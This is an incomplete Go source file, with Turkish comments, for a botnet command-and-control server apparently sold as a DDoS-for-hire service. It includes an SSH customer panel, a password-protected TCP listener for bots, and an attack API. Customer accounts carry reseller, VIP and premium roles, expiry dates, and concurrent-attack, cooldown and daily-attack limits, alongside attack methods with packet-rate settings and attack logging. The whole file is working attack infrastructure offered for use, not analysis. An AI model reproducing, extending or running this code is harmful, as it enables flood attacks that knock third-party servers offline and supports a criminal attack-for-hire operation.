package main

import (
	"bufio"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math/rand"
	"net"
	"net/http"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"golang.org/x/crypto/ssh"
	"golang.org/x/term"
)

type Config struct {
	SSHPort             int     `json:"ssh_port"`
	TCPPort             int     `json:"tcp_port"`
	APIPort             int     `json:"api_port"`
	TitleTemplate       string  `json:"title_template"`
	TitleUpdateInterval int     `json:"title_update_interval"`
	MaxAttack           int     `json:"max_attack"`
	Captcha             bool    `json:"captcha"`
	Logging             bool    `json:"logging"`
	TemplateAnim        bool    `json:"template_anim"`
	TemplateAnimSpeed   float64 `json:"template_anim_speed"`
	BotPassword         string  `json:"bot_password"`
}

type User struct {
	Username string `json:"username"`
	Password string `json:"password"`
	// Role: owner, admin, reseller, elite, supporter, premium
	// owner ve admin tam yetkili; reseller hesap yonetim komutlarini kullanabilir.
	Role         string `json:"role"`
	// Vip ve Star, method erisim bayraklaridir; role'dan bagimsizdir.
	Vip          bool   `json:"vip"`
	Star         bool   `json:"star"`
	ExpiryDate   string `json:"expiry_date"`
	CreationTime string `json:"creation_time"`
	Concurrent   int    `json:"concurrent"`
	Cooldown     int    `json:"cooldown"`
	SpamBypass   bool   `json:"spam_bypass"`
	MaxTime      int    `json:"max_time"`
	Theme        string `json:"theme"`
	TotalAttacks     int    `json:"total_attacks"`
	DailyAttackLimit int    `json:"daily_attack_limit"`
	LastAttack       string `json:"last_attack"`
	Ban              bool   `json:"ban"`
	ApiAccess        bool   `json:"api_access"`
}

type BotInfo struct {
	Conn net.Conn
	Arch string
	Mu   sync.Mutex
}

type Method struct {
	DefaultPort  int    `json:"default_port"`
	TargetFormat string `json:"target_format"`
	MinTime      int    `json:"min_time"`
	MaxTime      int    `json:"max_time"`
	PPS          int    `json:"pps"`
	ThreadCount  int    `json:"thread_count"`
	Star         bool   `json:"star"`
	Vip          bool   `json:"vip"`
	User         bool   `json:"user"`
}

type OngoingAttack struct {
	ID       int
	Username string
	Method   string
	Target   string
	Port     int
	Time     int
	StartAt  time.Time
}

// Blacklist, json/blacklist.json'dan yuklenen kara liste verilerini tutar.
// Domains: tam domain eslesmesi (ornek: "example.com")
// IPs: tam IP eslesmesi (ornek: "1.2.3.4")
// URLs: hedef URL'nin belirtilen deger ile basladigini kontrol eder
type Blacklist struct {
	Domains []string `json:"domains"`
	IPs     []string `json:"ips"`
	URLs    []string `json:"urls"`
}

var blacklistMu sync.RWMutex
var globalBlacklist Blacklist

// Role, roles.json'dan yuklenen yetki tanimini temsil eder.
// permission_lvl: rol seviyesi (yuksek = daha yetkili).
// Komut bazli izinler: true = bu komuta erisim var.
type Role struct {
	RoleName          string `json:"role_name"`
	PermissionLvl     int    `json:"permission_lvl"`
	BanPerm           bool   `json:"ban_perm"`
	UnbanPerm         bool   `json:"unban_perm"`
	KickPerm          bool   `json:"kick_perm"`
	SetRolePerm       bool   `json:"set_role_perm"`
	SetVipPerm        bool   `json:"set_vip_perm"`
	SetStarPerm       bool   `json:"set_star_perm"`
	SetSpambypassPerm bool   `json:"set_spambypass_perm"`
	SetConcurrentPerm bool   `json:"set_concurrent_perm"`
	SetCooldownPerm   bool   `json:"set_cooldown_perm"`
	SetNickPerm       bool   `json:"set_nick_perm"`
	SetDayPerm        bool   `json:"set_day_perm"`
	SetTimePerm       bool   `json:"set_time_perm"`
	SetPasswordPerm   bool   `json:"set_password_perm"`
	AddDayPerm           bool   `json:"add_day_perm"`
	AddDayAllPerm        bool   `json:"add_day_all_perm"`
	DeleteAccountPerm    bool   `json:"delete_account_perm"`
	CreateAccountPerm    bool   `json:"create_account_perm"`
	ReloadPerm           bool   `json:"reload_perm"`
	SetDailyAttackPerm   bool   `json:"set_daily_attack_perm"`
	// DisableAttacksPerm: true ise kullanici disable_attacks komutunu kullanabilir.
	DisableAttacksPerm   bool   `json:"disable_attacks_perm"`
	// AdminPanelAccess: true ise kullanici admin paneline erisebilir.
	AdminPanelAccess     bool   `json:"admin_panel_access"`
}

var rolesMu sync.RWMutex
var roleMap map[string]*Role // key: lowercase rol adi

var bots sync.Map
var methods map[string]Method
var methodsMu sync.RWMutex

// sessionEntry, bir oturumu benzersiz ID ile birlikte saklar.
// Index tabanli silme yerine ID eslesmeyle silme yapilir — race condition onlenir.
type sessionEntry struct {
	id       uint64
	cancelFn func()
}

// activeSessions tracks all active SSH sessions for kick support.
// key: username (string) -> []sessionEntry
// Birden fazla oturum olabilecegi icin slice kullaniyoruz.
var sessionsMu sync.Mutex
var activeSessions = make(map[string][]sessionEntry)
var sessionIDCounter uint64

var ongoingMu sync.RWMutex
var ongoingAttacks []OngoingAttack
var attackIDCounter int

// usersMu protects userMap for safe concurrent reads/writes (total_attacks, last_attack updates)
var usersMu sync.RWMutex
var userMap map[string]*User

// usersFilePath holds the path to users.json for disk persistence
var usersFilePath string

// Runtime config fields that can be updated via reload without restarting.
// ssh_port and tcp_port are excluded — changing ports requires reopening listeners.
var configMu sync.RWMutex
var runtimeMaxAttack int
var runtimeBotPassword string

// attacksDisabled, tum saldiri kanallarini (SSH + API + C2) kapatmak icin kullanilir.
// true ise hicbir kullanici/API saldiri gonderemez; false ise normal calisma.
var attacksDisabledMu sync.RWMutex
var attacksDisabled bool

// isAttacksDisabled, saldiri engelleme durumunu thread-safe olarak doner.
func isAttacksDisabled() bool {
	attacksDisabledMu.RLock()
	defer attacksDisabledMu.RUnlock()
	return attacksDisabled
}

// setAttacksDisabled, saldiri engelleme durumunu thread-safe olarak ayarlar.
func setAttacksDisabled(val bool) {
	attacksDisabledMu.Lock()
	attacksDisabled = val
	attacksDisabledMu.Unlock()
}
var runtimeAPIPort int
var runtimeTitleTemplate string
var runtimeTitleUpdateInterval int
var runtimeCaptcha bool
var runtimeLogging bool
var runtimeTemplateAnim bool
var runtimeTemplateAnimSpeed float64

// Log dosyasi handle'lari — baslangicta bir kez acilir, program boyunca kullanilir.
var (
	logMu          sync.Mutex
	attackLogFile  *os.File
	loginLogFile   *os.File
	adminLogFile   *os.File
	connLogFile    *os.File
	errorLogFile   *os.File
)

// logTimestamp, log satirlari icin "[2006-01-02 15:04:05]" formatinda zaman damgasi doner.
func logTimestamp() string {
	return "[" + time.Now().Format("2006-01-02 15:04:05") + "]"
}

// isLoggingEnabled, logging'in aktif olup olmadigini thread-safe olarak kontrol eder.
func isLoggingEnabled() bool {
	configMu.RLock()
	defer configMu.RUnlock()
	return runtimeLogging
}

// writeLog, belirtilen dosyaya "[tarih saat] mesaj\n" formatinda yazar.
// Logging kapali veya dosya nil ise sessizce atlar.
func writeLog(f *os.File, msg string) {
	if !isLoggingEnabled() || f == nil {
		return
	}
	logMu.Lock()
	defer logMu.Unlock()
	fmt.Fprintf(f, "%s %s\n", logTimestamp(), msg)
}

// writeError, hata mesajlarini logs/error_log.txt dosyasina yazar.
// Logging kapali olsa bile calisir; kritik sistem hatalarini kayit altina alir.
func writeError(msg string) {
	logMu.Lock()
	defer logMu.Unlock()
	if errorLogFile != nil {
		fmt.Fprintf(errorLogFile, "%s %s\n", logTimestamp(), msg)
	}
	// Dosya acilamamissa stderr'e de yaz; hicbir hata sessizce kaybolmasin.
	log.Printf("[ERROR] %s", msg)
}

// initLogFiles, logs/ klasorunu ve log dosyalarini olusturur/acar.
func initLogFiles() error {
	if err := os.MkdirAll("./logs", 0755); err != nil {
		return fmt.Errorf("logs klasoru olusturulamadi: %w", err)
	}

	var err error

	// error_log.txt en once acilir; diger dosyalar acilamazsa oraya yazilabilsin.
	errorLogFile, err = os.OpenFile("./logs/error_log.txt", os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return fmt.Errorf("error_log.txt acilamadi: %w", err)
	}

	attackLogFile, err = os.OpenFile("./logs/attack_log.txt", os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return fmt.Errorf("attack_log.txt acilamadi: %w", err)
	}

	loginLogFile, err = os.OpenFile("./logs/login_log.txt", os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return fmt.Errorf("login_log.txt acilamadi: %w", err)
	}

	adminLogFile, err = os.OpenFile("./logs/admin_logs.txt", os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return fmt.Errorf("admin_logs.txt acilamadi: %w", err)
	}

	connLogFile, err = os.OpenFile("./logs/connection_log.txt", os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return fmt.Errorf("connection_log.txt acilamadi: %w", err)
	}

	return nil
}

// globalTemplates: tum aktif oturumlar tarafindan paylasilan template'leri korur.
// reload komutu bu degerleri gunceller; her oturum okuma sirasinda guncel halini alir.
var globalTemplatesMu sync.RWMutex
var globalPromptTemplate string
var globalPlanTemplate string
var globalHelpTemplate string
var globalListTemplate string
var globalMethodsTemplate string
var globalAdminTemplate string
var globalBannerTemplate string
var globalAttackSentTemplate string
var globalBannedTemplate string
var globalInvalidCommandTemplate string
var globalNoPermissionTemplate string
var globalMissingParamsTemplate string
var globalCooldownTemplate string
var globalConcurrentLimitTemplate string
var globalGlobalLimitTemplate string

// tryAddOngoing atomically checks both global max attack limit and per-user concurrent limit,
// then adds the attack if both checks pass.
// Reason codes: "global_limit" veya "concurrent_limit" — caller template'e gore mesaj uretir.
func tryAddOngoing(a OngoingAttack, maxAttack int, userConcurrent int) (int, bool, string, int, int) {
	ongoingMu.Lock()
	defer ongoingMu.Unlock()

	// Global max attack limit
	if maxAttack > 0 && len(ongoingAttacks) >= maxAttack {
		return 0, false, "global_limit", len(ongoingAttacks), maxAttack
	}

	// Per-user concurrent limit
	if userConcurrent > 0 {
		userCount := 0
		for _, ongoing := range ongoingAttacks {
			if ongoing.Username == a.Username {
				userCount++
			}
		}
		if userCount >= userConcurrent {
			return 0, false, "concurrent_limit", userCount, userConcurrent
		}
	}

	attackIDCounter++
	a.ID = attackIDCounter
	ongoingAttacks = append(ongoingAttacks, a)
	return a.ID, true, "", 0, 0
}

func removeOngoing(id int) {
	ongoingMu.Lock()
	defer ongoingMu.Unlock()
	for i, a := range ongoingAttacks {
		if a.ID == id {
			ongoingAttacks = append(ongoingAttacks[:i], ongoingAttacks[i+1:]...)
			return
		}
	}
}

func getOngoing() []OngoingAttack {
	ongoingMu.RLock()
	defer ongoingMu.RUnlock()
	cp := make([]OngoingAttack, len(ongoingAttacks))
	copy(cp, ongoingAttacks)
	return cp
}

func main() {

	config, err := loadConfig("./json/config.json")
	if err != nil {
		log.Fatal("Konfigurasyon yuklenemedi:", err)
	}

	// Runtime config alanlarini global degiskenlere aktar
	configMu.Lock()
	runtimeMaxAttack = config.MaxAttack
	runtimeBotPassword = config.BotPassword
	runtimeAPIPort = config.APIPort
	runtimeTitleTemplate = config.TitleTemplate
	runtimeTitleUpdateInterval = config.TitleUpdateInterval
	runtimeCaptcha = config.Captcha
	runtimeLogging = config.Logging
	runtimeTemplateAnim = config.TemplateAnim
	runtimeTemplateAnimSpeed = config.TemplateAnimSpeed
	configMu.Unlock()

	// Log dosyalarini baslat; hata olursa stderr'e yaz ve devam et.
	if err := initLogFiles(); err != nil {
		log.Printf("UYARI: Log dosyalari acilamadi: %v", err)
	}

	usersFilePath = "./json/users.json"
	users, err := loadUsers(usersFilePath)
	if err != nil {
		log.Fatal("Kullanicilar yuklenemedi:", err)
	}

	// Build userMap as pointer map for mutable access
	usersMu.Lock()
	userMap = make(map[string]*User)
	for i := range users {
		userMap[users[i].Username] = &users[i]
	}
	usersMu.Unlock()

	privateBytes, err := os.ReadFile("host_key")
	if err != nil {
		log.Fatal("Host key dosyasi okunamadi:", err)
	}

	private, err := ssh.ParsePrivateKey(privateBytes)
	if err != nil {
		log.Fatal("Host key parse hatasi:", err)
	}

	// passwordMap kaldirildi, auth dogrudan userMap uzerinden yapiliyor.
	// NOT: Ban ve expiry kontrolu kasitli olarak burada yapilmiyor. SSH protokolu auth
	// hatalarini client'a "permission denied" olarak gosterir; kullanici gercek
	// sebebi goremez. Bunun yerine kullanici kabul edilip oturum acilir, mesaj
	// gosterilir ve baglanti kapatilir (bkz. handleSSHSession).
	sshConfig := &ssh.ServerConfig{
		PasswordCallback: func(c ssh.ConnMetadata, pass []byte) (*ssh.Permissions, error) {
			usersMu.RLock()
			u, ok := userMap[c.User()]
			usersMu.RUnlock()
			if !ok || u.Password != string(pass) {
				return nil, fmt.Errorf("sifre reddedildi")
			}
			return nil, nil
		},
	}

	sshConfig.AddHostKey(private)

	// loadMethods IO islemi kilit disinda yapilir; sadece atama kilitlenir.
	loadedMethods, err := loadMethods("./json/methods.json")
	methodsMu.Lock()
	if err != nil {
		// (terminal log susturuldu)
		methods = make(map[string]Method)
	} else {
		methods = loadedMethods
	}
	methodsMu.Unlock()

	// roles.json yukle
	loadedRoles, err := loadRoles("./json/roles.json")
	rolesMu.Lock()
	if err != nil {
		// (terminal log susturuldu)
		roleMap = defaultRoles()
	} else {
		roleMap = loadedRoles
	}
	rolesMu.Unlock()

	// blacklist.json yukle
	loadedBlacklist, err := loadBlacklist("./json/blacklist.json")
	blacklistMu.Lock()
	if err != nil {
		// (terminal log susturuldu)
		globalBlacklist = Blacklist{}
	} else {
		globalBlacklist = loadedBlacklist
	}
	blacklistMu.Unlock()

	// Template'leri yukle ve global store'a yaz — tum oturumlar buradan okur.
	globalTemplatesMu.Lock()

	if p, loadErr := loadPromptTemplate("./utils/assets/input.tfx"); loadErr != nil {
		// (terminal log susturuldu)
		globalPromptTemplate = "botnet - connected: {bots} - User: {user} > "
	} else {
		globalPromptTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/plan.tfx"); loadErr != nil {
		// (terminal log susturuldu)
		globalPlanTemplate = "Username: [username]\nRole: [role]\nVIP: [vip] | Star: [star]\n"
	} else {
		globalPlanTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/help.tfx"); loadErr != nil {
		// (terminal log susturuldu)
		globalHelpTemplate = "Komutlar: help, list, methods, ongoing, plan, exit\n"
	} else {
		globalHelpTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/list.tfx"); loadErr != nil {
		// (terminal log susturuldu)
		globalListTemplate = "x86: [x86_bots] | x64: [x64_bots] | arm: [arm_bots] | other: [other_bots] | total: [total_bots]\n"
	} else {
		globalListTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/methods.tfx"); loadErr != nil {
		// (terminal log susturuldu)
		globalMethodsTemplate = "Mevcut methodlar icin methods.tfx dosyasini duzenleyin.\n"
	} else {
		globalMethodsTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/admin.tfx"); loadErr != nil {
		// (terminal log susturuldu)
		globalAdminTemplate = "Admin Komutlari:\n  ban, kick, set_role, set_vip, set_star\n  set_spambypass, set_concurrent, set_cooldown, set_nick\n  set_day, set_time, add_day, add_day_all\n  delete_account, create_account\n"
	} else {
		globalAdminTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/banner.tfx"); loadErr != nil {
		// (terminal log susturuldu)
		globalBannerTemplate = "=== Hosgeldiniz ===\n"
	} else {
		globalBannerTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/attack_sent.tfx"); loadErr != nil {
		// (terminal log susturuldu)
		globalAttackSentTemplate = "Attack gonderildi: [target] [port] [time]\n"
	} else {
		globalAttackSentTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/banned.tfx"); loadErr != nil {
		// (terminal log susturuldu)
		globalBannedTemplate = "Hesabiniz yasaklanmistir. Lutfen yonetici ile iletisime gecin.\n"
	} else {
		globalBannedTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/invalid_command.tfx"); loadErr != nil {
		globalInvalidCommandTemplate = "Bilinmeyen komut: [command]\n"
	} else {
		globalInvalidCommandTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/no_permission.tfx"); loadErr != nil {
		globalNoPermissionTemplate = "Bu komut icin yetkiniz yok.\n"
	} else {
		globalNoPermissionTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/missing_params.tfx"); loadErr != nil {
		globalMissingParamsTemplate = "Eksik parametre! Kullanim: [method] <target> <port> <time>\n"
	} else {
		globalMissingParamsTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/cooldown.tfx"); loadErr != nil {
		globalCooldownTemplate = "Cooldown suresindeyken yeni saldiri baslatamazsiniz! Kalan sure: [remaining]s\n"
	} else {
		globalCooldownTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/concurrent_limit.tfx"); loadErr != nil {
		globalConcurrentLimitTemplate = "Es zamanli saldiri limitinize ulastiniz! ([current]/[max])\n"
	} else {
		globalConcurrentLimitTemplate = p
	}

	if p, loadErr := loadPromptTemplate("./utils/assets/global_limit.tfx"); loadErr != nil {
		globalGlobalLimitTemplate = "Maksimum es zamanli saldiri limitine ulasildi! ([current]/[max])\n"
	} else {
		globalGlobalLimitTemplate = p
	}

	globalTemplatesMu.Unlock()

	go startSaveDiskWorker()
	go startBotServer(config.TCPPort)
	if config.APIPort > 0 {
		go startAPIServer(config.APIPort)
	}
	startSSHServer(config.SSHPort, sshConfig)

}

func loadConfig(path string) (*Config, error) {
	file, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer file.Close()
	var config Config
	decoder := json.NewDecoder(file)
	err = decoder.Decode(&config)
	if err != nil {
		return nil, err
	}
	return &config, nil
}

func loadUsers(path string) ([]User, error) {
	file, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer file.Close()
	var users []User
	decoder := json.NewDecoder(file)
	err = decoder.Decode(&users)
	return users, err
}

func loadPromptTemplate(path string) (string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return "", err
	}
	return string(data), nil
}

func loadMethods(path string) (map[string]Method, error) {
	file, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer file.Close()
	var m map[string]Method
	decoder := json.NewDecoder(file)
	err = decoder.Decode(&m)
	if err != nil {
		return nil, err
	}

	normalized := make(map[string]Method)
	for k, v := range m {
		normalized[strings.ToUpper(k)] = v
	}

	return normalized, nil
}

// saveUsersToDisk writes the current userMap state back to users.json atomically.
// Writes to a temp file first, then renames to avoid corruption on crash.
// defaultRoles, roles.json bulunamazsa kullanilacak temel rol tanimlarini doner.
// Bu, sistemi her zaman ayakta tutar.
func defaultRoles() map[string]*Role {
	owner := &Role{
		RoleName: "Owner", PermissionLvl: 9999,
		BanPerm: true, UnbanPerm: true, KickPerm: true,
		SetRolePerm: true, SetVipPerm: true, SetStarPerm: true,
		SetSpambypassPerm: true, SetConcurrentPerm: true, SetCooldownPerm: true, SetNickPerm: true,
		SetDayPerm: true, SetTimePerm: true, SetPasswordPerm: true,
		AddDayPerm: true, AddDayAllPerm: true,
		DeleteAccountPerm: true, CreateAccountPerm: true,
		ReloadPerm: true, SetDailyAttackPerm: true, DisableAttacksPerm: true, AdminPanelAccess: true,
	}
	admin := &Role{
		RoleName: "Admin", PermissionLvl: 900,
		BanPerm: true, UnbanPerm: true, KickPerm: true,
		SetRolePerm: true, SetVipPerm: true, SetStarPerm: true,
		SetSpambypassPerm: true, SetConcurrentPerm: true, SetCooldownPerm: true, SetNickPerm: true,
		SetDayPerm: true, SetTimePerm: true, SetPasswordPerm: true,
		AddDayPerm: true, AddDayAllPerm: true,
		DeleteAccountPerm: true, CreateAccountPerm: true,
		ReloadPerm: true, SetDailyAttackPerm: true, DisableAttacksPerm: true, AdminPanelAccess: true,
	}
	reseller := &Role{
		RoleName: "Reseller", PermissionLvl: 100,
		CreateAccountPerm: true, DeleteAccountPerm: true,
		SetDayPerm: true, AddDayPerm: true, AddDayAllPerm: true,
		SetNickPerm: true, SetConcurrentPerm: true, SetCooldownPerm: true,
		SetTimePerm: true, SetSpambypassPerm: true, SetDailyAttackPerm: true,
		AdminPanelAccess: true,
	}
	premium := &Role{RoleName: "Premium", PermissionLvl: 1}
	return map[string]*Role{
		"owner":   owner,
		"admin":   admin,
		"reseller": reseller,
		"premium": premium,
	}
}

// loadRoles, roles.json'dan rol tanimlarini yukler.
// JSON formati: key=lowercase_rol_adi, value=Role struct.
func loadRoles(path string) (map[string]*Role, error) {
	file, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer file.Close()
	var raw map[string]Role
	if err := json.NewDecoder(file).Decode(&raw); err != nil {
		return nil, err
	}
	result := make(map[string]*Role, len(raw))
	for k, v := range raw {
		v := v // loop capture
		key := strings.ToLower(k)
		result[key] = &v
	}
	return result, nil
}

// loadBlacklist, json/blacklist.json dosyasini okuyarak Blacklist struct'ini doner.
// Dosya bulunamazsa veya parse edilemezse bos bir Blacklist doner (hata loglanir).
func loadBlacklist(path string) (Blacklist, error) {
	file, err := os.Open(path)
	if err != nil {
		return Blacklist{}, err
	}
	defer file.Close()
	var bl Blacklist
	if err := json.NewDecoder(file).Decode(&bl); err != nil {
		return Blacklist{}, err
	}
	return bl, nil
}

// extractHost, bir URL'den sadece host (domain) kismini cikarir.
// Scheme (http/https), path, query, fragment ve port kaldirilir.
// Ornek: "https://test.com/asd?x=1" -> "test.com"
//         "https://test.com:8080/"   -> "test.com"
func extractHost(rawURL string) string {
	s := rawURL
	// Scheme kaldir
	if idx := strings.Index(s, "://"); idx != -1 {
		s = s[idx+3:]
	}
	// Path/query/fragment kaldir
	if idx := strings.IndexAny(s, "/?#"); idx != -1 {
		s = s[:idx]
	}
	// Port kaldir (IPv6 icin net.SplitHostPort kullan, basaramazsa direkt kes)
	if host, _, err := net.SplitHostPort(s); err == nil {
		s = host
	}
	return strings.ToLower(strings.TrimSpace(s))
}

// normalizeURL, bir URL'yi karsilastirma icin normalize eder:
// - Scheme + host kucuk harfe cevirilir
// - Trailing slash eklenir (path yoksa veya sadece "/" ise)
// Bu sayede "https://test.com" ve "https://test.com/" ayni kabul edilir.
func normalizeURL(rawURL string) string {
	s := strings.ToLower(rawURL)
	// Scheme ayir
	scheme := ""
	rest := s
	if idx := strings.Index(s, "://"); idx != -1 {
		scheme = s[:idx+3]
		rest = s[idx+3:]
	}
	// Host + path ayir
	host := rest
	path := "/"
	if idx := strings.IndexAny(rest, "/?#"); idx != -1 {
		host = rest[:idx]
		path = rest[idx:]
	}
	// Trailing slash garantile (sadece host varsa)
	if path == "" {
		path = "/"
	}
	return scheme + host + path
}

// isBlacklisted, verilen target'in kara listede olup olmadigini kontrol eder.
// target_format "ip" ise IP listesine, "http"/"https" ise URL ve domain listesine bakilir.
//
// URL listesi: blacklist'teki URL normalize edilir; target de normalize edilir.
//   Hedef URL, kara liste URL'si ile eslesiyorsa veya onun altindaki bir path ise engellenir.
//   Ornek: blacklist="https://test.com/" -> "https://test.com", "https://test.com/asd" hepsi engellenir.
//
// Domain listesi: tam domain veya TLD suffix eslesmesi yapilir.
//   Ornek: blacklist="gov" -> "ahmet.gov", "bakanlik.gov.tr" engellenir.
//   Ornek: blacklist="test.com" -> "test.com", "sub.test.com" engellenir.
func isBlacklisted(target, targetFormat string) (bool, string) {
	blacklistMu.RLock()
	bl := globalBlacklist
	blacklistMu.RUnlock()

	switch strings.ToLower(targetFormat) {
	case "ip":
		for _, ip := range bl.IPs {
			if strings.TrimSpace(target) == strings.TrimSpace(ip) {
				return true, fmt.Sprintf("[!] Hedef IP kara listede: %s", target)
			}
		}

	case "http", "https":
		host := extractHost(target)
		normTarget := normalizeURL(target)

		// --- URL listesi kontrolu ---
		// Her blacklist URL'si normalize edilir; hedef o URL ile baslamalıdır.
		// "https://test.com/" blacklist'i "https://test.com/asd" i de engeller.
		for _, blURL := range bl.URLs {
			normBL := normalizeURL(blURL)
			if strings.HasPrefix(normTarget, normBL) {
				return true, fmt.Sprintf("[!] Hedef URL kara listede: %s", target)
			}
		}

		// --- Domain listesi kontrolu ---
		// blacklist domain degeri "gov", "mil", "edu" gibi TLD olabilir
		// veya "example.com" gibi tam domain olabilir.
		//
		// Eslesme kurallari:
		//   host == domain             (tam eslesme: "gov" -> "gov" veya "test.com" -> "test.com")
		//   host ends with "."+domain  (subdomain: "gov" -> "ahmet.gov", "test.com" -> "sub.test.com")
		//   host ends with "."+domain+".XX" (ara segment: "gov" -> "test.gov.tr")
		for _, blDomain := range bl.Domains {
			blDomain = strings.ToLower(strings.TrimSpace(blDomain))
			if blDomain == "" {
				continue
			}
			if host == blDomain {
				return true, fmt.Sprintf("[!] Hedef domain kara listede: %s", host)
			}
			// ".gov" veya ".gov." seklinde iceriyorsa engelle
			// Bu kural hem "ahmet.gov" hem "test.gov.tr" i yakalar
			if strings.HasSuffix(host, "."+blDomain) ||
				strings.Contains(host, "."+blDomain+".") {
				return true, fmt.Sprintf("[!] Hedef domain kara listede: %s", host)
			}
		}
	}
	return false, ""
}

// getRoleOf verilen kullanicinin rol tanimini doner.
// Rol bulunamazsa nil doner (hic yetki yok).
func getRoleOf(username string) *Role {
	usersMu.RLock()
	u, ok := userMap[username]
	usersMu.RUnlock()
	if !ok {
		return nil
	}
	rolesMu.RLock()
	r := roleMap[strings.ToLower(u.Role)]
	rolesMu.RUnlock()
	return r
}

// hasPerm verilen kullanicinin belirli bir permission'a sahip olup olmadigini doner.
// perm fonksiyonu, Role struct uzerinde ilgili boolean alani doner.
func hasPerm(username string, perm func(*Role) bool) bool {
	r := getRoleOf(username)
	if r == nil {
		return false
	}
	return perm(r)
}

// hasAdminPanelAccess kullanicinin admin paneline erisip erisemeyecegini doner.
func hasAdminPanelAccess(username string) bool {
	return hasPerm(username, func(r *Role) bool { return r.AdminPanelAccess })
}

// canActOnTarget: islem yapan kullanicinin permission_lvl'i hedef kullanicinin
// permission_lvl'inden kesinlikle yuksek olmalidir. Esit veya dusuk seviyedeki
// kullanicilara hicbir komut uygulanamaz.
// Kullanim alani: ban, unban, kick, delete_account — kendine uygulanamaz.
func canActOnTarget(adminUsername, targetUsername string) bool {
	adminRole := getRoleOf(adminUsername)
	targetRole := getRoleOf(targetUsername)
	if adminRole == nil {
		return false
	}
	// Hedef kullanicinin rolu tanimli degilse (premium/anonim), admin her zaman islem yapabilir.
	if targetRole == nil {
		return true
	}
	return adminRole.PermissionLvl > targetRole.PermissionLvl
}

// canActOnTargetOrSelf: SET tipi komutlar icin yetki kontrolu.
// Hedef kullanici islem yapanin kendisiyse her zaman izin verilir.
// Baska bir kullaniciysa canActOnTarget ile normal hiyerarsi kontrolu yapilir.
// Kullanim alani: set_vip, set_star, set_concurrent, set_cooldown, set_nick,
// set_password, set_day, set_time, set_daily_attack, set_spambypass, add_day,
// set_role — kendinize uygulayabilirsiniz.
func canActOnTargetOrSelf(adminUsername, targetUsername string) bool {
	if adminUsername == targetUsername {
		return true
	}
	return canActOnTarget(adminUsername, targetUsername)
}

// canSetRoleOnTarget: atayan rolun seviyesi, atanacak rolun seviyesinden yuksek olmali.
// Bu kural daha dusuk seviyeli kullanicilarin kendinden yuksek rol atamamasini saglar.
func canSetRoleOnTarget(adminUsername, targetRoleName string) bool {
	adminRole := getRoleOf(adminUsername)
	if adminRole == nil {
		return false
	}
	rolesMu.RLock()
	targetRole, ok := roleMap[strings.ToLower(targetRoleName)]
	rolesMu.RUnlock()
	if !ok {
		// Hedef rol tanimli degil; izin verilmez.
		return false
	}
	return adminRole.PermissionLvl > targetRole.PermissionLvl
}

// getAvailableRoleNames, rolMap'teki tum rol adlarini doner (kisi set_role girislerini validate etmek icin).
func getAvailableRoleNames() []string {
	rolesMu.RLock()
	defer rolesMu.RUnlock()
	names := make([]string, 0, len(roleMap))
	for k := range roleMap {
		names = append(names, k)
	}
	return names
}

// saveDiskCh, saveUsersToDisk isteklerini serialize eder.
// Kanal kapasitesi 1'dir; birden fazla eş zamanlı istek geldiğinde
// yalnızca bir yazma tetiklenir — goroutine fırtınası önlenir.
var saveDiskCh = make(chan struct{}, 1)

// startSaveDiskWorker, tek bir goroutine olarak başlatılır ve
// saveDiskCh kanalından gelen sinyalleri 200ms debounce ile işler.
// main() içinde go startSaveDiskWorker() olarak çağrılmalıdır.
func startSaveDiskWorker() {
	const debounce = 200 * time.Millisecond
	timer := time.NewTimer(0)
	if !timer.Stop() {
		<-timer.C
	}
	pending := false
	for {
		select {
		case <-saveDiskCh:
			if !pending {
				timer.Reset(debounce)
				pending = true
			}
		case <-timer.C:
			pending = false
			doSaveUsersToDisk()
		}
	}
}

// scheduleSaveUsersToDisk, disk yazma isteğini saveDiskCh'a iletir.
// Kanal dolu ise (zaten bir istek beklemekte) yeni istek sessizce düşer;
// beklekteki tek yazma zaten güncel snapshot'ı alacaktır.
func scheduleSaveUsersToDisk() {
	select {
	case saveDiskCh <- struct{}{}:
	default:
	}
}

// doSaveUsersToDisk, gerçek disk yazma işlemini yapar.
// Yalnızca startSaveDiskWorker goroutine'i tarafından çağrılır.
func doSaveUsersToDisk() {
	usersMu.RLock()
	snapshot := make([]User, 0, len(userMap))
	for _, u := range userMap {
		snapshot = append(snapshot, *u)
	}
	usersMu.RUnlock()

	data, err := json.MarshalIndent(snapshot, "", "  ")
	if err != nil {
		writeError(fmt.Sprintf("saveUsersToDisk: marshal hatasi: %v", err))
		return
	}

	tmpPath := usersFilePath + ".tmp"
	if err := os.WriteFile(tmpPath, data, 0644); err != nil {
		writeError(fmt.Sprintf("saveUsersToDisk: gecici dosya yazma hatasi: %v", err))
		return
	}

	if err := os.Rename(tmpPath, usersFilePath); err != nil {
		writeError(fmt.Sprintf("saveUsersToDisk: rename hatasi: %v", err))
	}
}

func getBotCount() int {
	count := 0
	bots.Range(func(_, _ interface{}) bool {
		count++
		return true
	})
	return count
}

// getBotArchCounts returns per-architecture bot counts and total.
